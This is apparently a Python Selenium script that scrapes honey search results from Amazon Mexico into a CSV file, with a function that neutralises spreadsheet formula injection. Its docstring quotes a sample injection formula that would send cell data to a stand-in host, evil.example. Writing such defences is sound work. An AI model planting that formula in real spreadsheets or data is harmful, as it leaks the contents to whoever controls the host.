from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.common.keys import Keys
import time
import csv

# Constants
filename = 'saved_search.csv'

_CSV_DANGEROUS_PREFIXES = ("=", "+", "-", "@", "\t", "\r")


def csv_safe(value):
    """
    Neutralize CSV/spreadsheet formula injection (CWE-1236).

    Product name/price/url fields are scraped directly from Amazon
    listing text, which is attacker-influenceable by anyone who can list
    a product (a malicious/compromised seller). They're written verbatim
    into saved_search.csv via csv.DictWriter; if a value starts with
    =, +, -, or @, it becomes a live formula when the CSV is later opened
    in Excel/Sheets -- e.g. a listing titled
    '=HYPERLINK("http://evil.example/?d="&A1,"x")' would execute rather
    than display as text. Prefixing with a single quote is the standard
    mitigation: Excel treats a leading ' as "force text".
    """
    if isinstance(value, str) and value.startswith(_CSV_DANGEROUS_PREFIXES):
        return "'" + value
    return value

def initialize_selenium():
    driver = webdriver.Chrome()
    driver.implicitly_wait(3)

    return driver

def land_main_page(driver):
    url = "https://www.amazon.com.mx"
    driver.get(url)

def search_product(driver, search):
    my_element = driver.find_element('id','twotabsearchtextbox')
    my_element.send_keys(search + Keys.ENTER)

def get_all_elements_in_page(driver):
    elements = driver.find_elements(By.XPATH, '//div[@role="listitem"]')

    return elements

def get_product_info(element):

    elements_per_product = element.text.split('\n')

    product = {}
    for x in elements_per_product:
        if 'vendido' in x.lower():
            continue
        elif 'patrocinado' in x.lower():
            continue
        elif 'amazon' in x.lower():
            continue
        else:
            product['name'] = x
            break
            
    for x in elements_per_product:
        if '$' in x:
            product['price'] = x
            break
            
    for x in elements_per_product:
        if '/' in x:
            x = x[:-1]
            product['price_per_unit'] = x
            break
    
    try:
        img = element.find_element(By.XPATH, './/img[contains(@class, "s-image")]')
        img_url = img.get_attribute('src')
        product['image_url'] = img_url
    except:
        print('no image url found')

    try:
        product_url = element.get_attribute("data-asin")
        product_url =  'https://www.amazon.com.mx/dp/' + product_url
        product['product_url'] = product_url
    except:
        print('no product url found')

    return {k: csv_safe(v) for k, v in product.items()}

def save_products_to_csv(products):
    try:
        products_old = []
        with open(filename, 'r') as file:
            reader = csv.DictReader(file)
            for row in reader:
                products_old.append(row)
        
        products_old.extend(products)

        if products_old:
            with open(filename, 'w') as file:
                fieldnames = ['name', 'price', 'price_per_unit', 'image_url', 'product_url']
                writer = csv.DictWriter(file, fieldnames=fieldnames)
                writer.writeheader()
                writer.writerows(products_old)
        else:
            print('nothing new to write')

    except Exception as e:
        print(e)
        print('creating new csv...')
        with open(filename, 'w') as file:
            fieldnames = ['name', 'price', 'price_per_unit', 'image_url', 'product_url']
            writer = csv.DictWriter(file, fieldnames=fieldnames)
            writer.writeheader()
            writer.writerows(products)

def main():
    page = 1
    search = 'miel'

    driver = initialize_selenium()
    land_main_page(driver)
    search_product(driver, search)


    while True:
        print('page:', page)
        time.sleep(5)
        elements = get_all_elements_in_page(driver)
        products_new = []
        for element in elements:
            product = get_product_info(element)
            products_new.append(product)

        save_products_to_csv(products_new)

        try:
            next_btn = driver.find_element(By.XPATH, '//a[contains(@class,"s-pagination-next") and not(contains(@aria-disabled,"true"))]')
            next_btn.click()
            page += 1
        except:
            print("No more pages. Done.")
            break

    driver.quit()

if __name__ == '__main__':
    main()
    # products_old = []
    # with open(filename, 'r') as file:
    #     reader = csv.DictReader(file)
    #     for row in reader:
    #         products_old.append(row)

    # #products_old.extend([])
    # print(len(products_old))
